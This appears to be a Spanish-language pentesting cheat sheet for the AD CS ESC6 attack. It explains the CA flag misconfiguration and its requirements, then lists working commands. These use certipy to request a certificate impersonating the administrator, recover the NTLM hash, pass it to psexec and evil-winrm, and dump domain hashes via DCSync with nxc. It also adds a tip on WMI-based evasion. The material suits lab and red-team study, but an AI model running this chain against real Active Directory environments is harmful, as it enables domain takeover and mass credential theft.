# ADCS Attacks 

Tags: #Windows #PrivEsc #ESC #Linux #ADCS #ESC6 

# ESC6 - EDITF_ATTRIBUTESUBJECTALTNAME2

## ¿Por qué funciona?

* El flag `EDITF_ATTRIBUTESUBJECTALTNAME2` en la CA permite agregar un **SAN en los atributos de la petición** → en **cualquier template**
* Ya no necesitamos `Enrollee Supplies Subject` → cualquier template con **EKU de autenticación** (ej. `User`) se vuelve explotable como ESC1
* La CA no valida el SAN → firma el certificado con el UPN que mandamos

! Desde el parche de mayo 2022 (KB5014754) la CA agrega la **SID extension** del solicitante → el SAN no coincide con el SID y falla con strong mapping
! Hoy solo es explotable combinado con un template **sin security extension** (ESC9) o si la CA la deshabilita (ESC16)

---

La CA tiene habilitado el flag `EDITF_ATTRIBUTESUBJECTALTNAME2`, que permite especificar un SAN arbitrario en la petición sin importar la configuración del template.

Requisitos:
* **CA** → flag `EDITF_ATTRIBUTESUBJECTALTNAME2` habilitado (`User Specified SAN: Enabled` en certipy)
* **Template** con **EKU de autenticación** y **Enrollment Rights** para nosotros (ej. `User`)
* **Requires Manager Approval** → `False`
* Entorno sin parchear **o** template sin security extension (ESC9) **o** CA con la extensión deshabilitada (ESC16)

## Enumeración General 

```bash 
# Buscar certificados vulnerables 
❯ certipy-ad find -u 'user' -p 'P@$$w0rd123!' -dc-ip IP_DC -vulnerable -stdout

Donde se obtiene:
	- CA Name 
	- Template Name  
	- Enrollment Rights -> (Quién puede solicitar el certificado directamente)
	- Enabled = FALSE   # Quiere decir que la plantilla no esta publicada 
	- Enrollee Supplies Subject = TRUE   # Quiere decir que vulnerable a ESC1
```
## ESC 6: Forma 1 

```bash 
Paso 1:
❯ certify-ad req -u 'user@Domain.corp' -p 'P@$$w0rd123!' -ca 'CA_Name' -template 'User' -upn 'administrator@Domain.corp' -dc-ip IP_DC -target Target_Server_Name

	# template = User (Aquí se puede usar cualquier plantilla)
	# target = Servidor donde se usa la plantilla 
```

```bash 
Paso 2:
# Autenticarse usando el certificado obtenido un TGT para obtener el HASH NTLM
❯ certipy-ad auth -pfx administrator.pfx -dc-ip IP_DC

Paso 3:
# Conectarse al server como Administrator 
❯ impacket-psexec administrator@<IP> -hashes :NThash
❯ evil-winrm -i IP_DC -u Administrator -H 7a8d4e04986afa8ed4060f75e5a0b3ff

# DCSync 
❯ nxc smb IP_DC -u Administrator -H 7a8d4e04986afa8ed4060f75e5a0b3ff --ntds 


NOTA:
	- Si no funciona utilizar 'WMIExec2' para la evasión y conexión mediante WMI
	- Puede que el usuario 'Administrator' no funcione, por lo que se debe de ver en Bloodhound que otros usuarios son admin y emitir el certificaado a su nombre. 
```